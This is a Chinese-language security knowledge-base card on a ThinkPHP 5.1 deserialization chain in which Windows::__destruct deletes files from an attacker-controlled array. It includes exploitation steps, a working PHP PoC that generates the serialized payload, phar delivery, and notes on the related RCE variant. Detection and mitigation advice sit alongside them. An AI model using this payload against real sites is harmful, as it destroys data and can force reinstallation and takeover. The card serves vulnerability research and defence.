---
id: web-php-deserialization-thinkphp51-windows-removefiles-arbitrary-file-delete
title: ThinkPHP 5.1 反序列化任意文件删除：Windows::__destruct→removeFiles 对可控 files 数组逐个 file_exists 后 unlink
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp51-windows-removefiles-unlink-file-delete
tags:
- php
- thinkphp
- deserialization
- pop-chain
- destruct
- file-delete
- unlink
- filesystem
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1252
  verified_at: '2026-12-14T13:55:28+08:00'
  notes: 已对照原文核对 Windows::__destruct/removeFiles 源码与最小删除 PoC；原文明确需存在反序列化触发点、环境 TP5.1.38，未明确标注受影响版本区间，未设置 affected_versions
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp51-windows-removefiles-arbitrary-file-delete/
draft: false
kb_aliases:
- TP5.1 任意文件删除链
- Windows removeFiles unlink
- files 数组删除任意文件
- ThinkPHP 反序列化删除文件
---

## 一句话结论

ThinkPHP 5.1 的 `think\process\pipes\Windows::__destruct()` 会调用 `removeFiles()`，对反序列化可控的 `$this->files` 数组逐项 `file_exists($filename)` 后 `@unlink($filename)`；只要存在可控 `unserialize()` 入口，把 `files` 设为任意路径数组即可删除 Web 用户有权限删除的任意文件（如 install.lock、配置文件、其他用户上传物），且该析构入口与 TP5.x RCE 链共用。

## 原理

- **析构自动执行**：PHP 在对象销毁时自动调用 `__destruct()`；`Windows::__destruct()` 内容为 `$this->close(); $this->removeFiles();`，`close()` 只处理进程管道，`removeFiles()` 才是危险点。
- **可控 files 直达 unlink**：
  ```php
  private function removeFiles()
  {
      foreach ($this->files as $filename) {
          if (file_exists($filename)) {
              @unlink($filename);
          }
      }
      $this->files = [];
  }
  ```
  `$files` 是 private 属性，但反序列化会按序列化串直接还原属性值，私有/受保护可见性不构成限制（`\0类名\0files` 序列化名）；数组中放字符串路径时 `file_exists` 直接判断后 `unlink`，不需要任何对象或后续 gadget。
- **为什么成立**：`file_exists` 接受字符串路径，路径中可包含绝对路径与 `../`；`unlink` 以 Web 进程权限执行，PHP 对文件系统不做 open_basedir 之外的路径白名单（若启用 open_basedir 则受其约束）。
- **同前缀双用途**：若 `files` 元素是对象（如 `think\model\Pivot`），`file_exists` 会把对象当字符串处理而触发其 `__toString`，进入 TP5.x 的 toArray 系列 RCE 链；若元素是字符串，则退化为本条任意文件删除——同一个 `Windows::__destruct` 入口可分别用于删除文件或 RCE。
- **与 5.0 链的区别**：本 gadget 不依赖 `Pivot`/`Conversion`/`Request` 等后续类，只依赖 `think\process\pipes\Windows` 一个类，在裁剪了其他 gadget 类的环境中仍可用。

## 触发条件

- 目标为 ThinkPHP 5.1.x（原文调试环境 5.1.38），`think\process\pipes\Windows` 可被自动加载。
- 存在可控的 `unserialize()` 入口（应用自身反序列化点、phar metadata 触发等），且未限制 `allowed_classes`。
- 待删除文件对 Web 进程用户可写/可删（权限与 open_basedir 允许）；文件存在时 `file_exists` 返回 true 才会执行 unlink。

## 利用步骤

1. 确认反序列化入口（如 `unserialize(base64_decode($_GET['a']))`）与目标框架版本。
2. 构造 `Windows` 对象，`files` 设为要删除的绝对路径数组（多个可一次删除）。
3. 序列化并按要求编码（base64/urlencode）提交，触发 `__destruct`。
4. `removeFiles` 对每个路径 `file_exists` 后 `@unlink`，文件被删除；可删除 `install.lock` 使安装程序重新可访问，或删配置/缓存/他人上传文件。
5. phar 场景下把该对象图放入 phar metadata，用 `phar://` 触发文件函数（`file_exists`/`is_file`/`file_get_contents` 等）间接反序列化。

## PoC

```php
<?php
namespace think\process\pipes;

class Pipes {}

class Windows extends Pipes
{
    private $files = [];

    public function __construct()
    {
        $this->files = ['C:/wwwroot/install.lock'];  // 可放多个待删路径
    }
}

echo base64_encode(serialize(new Windows()));
```

```text
反序列化 → Windows::__destruct → removeFiles → foreach files: file_exists($path) → @unlink($path)
```

## 变体与关联

- **同入口 RCE 链**：`files` 放 `think\model\Pivot` 对象即触发 `__toString`，接 TP5.1 链一（Request::__call→filterValue）或链二（withAttr 变量函数）执行命令；本卡是其“字符串路径”变体。
- **投递面**：可放入 phar metadata 由 `phar://` 文件操作触发；库内 `web-php-deserialization-myucms-download-is-file-phar-thinkphp50-file-delete` 是 MyuCMS 产品上用 TP5.0 链做文件删除的实例，本卡是 TP5.1 框架级最小 gadget。
- **同族**：PhpOffice XMLWriter 等“__destruct 对可控路径 unlink”的反序列化删除链；服务端任意文件删除的常见危害是删 install.lock 触发重装、删安全配置或竞争写入。
- **修复**：`unserialize` 使用 `allowed_classes`；框架升级；`Windows` 的 files 在反序列化时重置（`__wakeup` 清空）或改为不可序列化的运行时状态。

## 检测与防御

- 检测：序列化串出现 `think\process\pipes\Windows` 与 `files` 属性路径数组；Web 目录内 install.lock/配置文件的删除事件与随后安装页访问。
- 防御：反序列化白名单；open_basedir 限制；关键文件放到 Web 用户不可删目录；监控关键文件删除与安装程序访问。
